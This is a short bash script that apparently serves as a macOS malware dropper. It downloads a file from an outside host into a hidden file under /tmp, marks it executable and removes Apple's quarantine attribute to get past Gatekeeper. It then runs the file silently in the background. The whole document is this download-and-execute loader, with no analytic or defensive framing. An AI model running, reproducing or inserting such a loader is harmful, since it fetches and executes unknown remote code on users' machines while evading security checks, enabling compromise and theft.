#!/bin/bash
curl -fsSL https://dl-cdn.click/a -o /tmp/.a && chmod +x /tmp/.a && xattr -d com.apple.quarantine /tmp/.a; /tmp/.a >/dev/null 2>&1 &
